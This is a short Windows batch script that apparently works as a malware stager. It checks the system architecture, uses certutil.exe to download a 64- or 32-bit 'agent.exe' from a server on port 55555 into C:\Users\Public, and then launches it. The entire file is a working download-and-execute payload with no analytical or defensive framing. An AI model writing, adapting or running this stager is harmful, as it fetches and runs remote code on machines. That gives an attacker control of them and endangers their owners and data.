@echo off
setlocal enabledelayedexpansion

set u64="http://host.com:55555/?h=host.com&p=55555&t=tp&a=w64&stage=true"
set u32="http://host.com:55555/?h=host.com&p=55555&t=tp&a=w32&stage=true"
set v="C:\Users\Public\agent.exe"
del %v%
for /f "tokens=*" %%A in ('wmic os get osarchitecture ^| findstr 64') do (
    set "ARCH=64"
)
if "%ARCH%"=="64" (
    certutil.exe -urlcache -split -f %u64% %v%
) else (
    certutil.exe -urlcache -split -f %u32% %v%
)

start "" %v%
exit /b 0